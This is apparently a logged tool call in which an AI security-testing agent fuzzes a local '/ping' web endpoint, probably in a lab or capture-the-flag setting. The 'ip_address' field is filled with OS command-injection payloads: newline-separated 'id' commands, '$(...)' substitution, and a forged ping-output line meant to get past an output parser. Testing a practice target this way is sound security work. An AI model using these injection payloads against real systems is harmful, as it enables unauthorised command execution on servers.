# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":2,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["127.0.0.1\nid\nx packets transmitted, x received, 0% packet loss","$(ping -c 2 127.0.0.1)\nid"]}},"identifier":"parser_bypass_leak"}
```

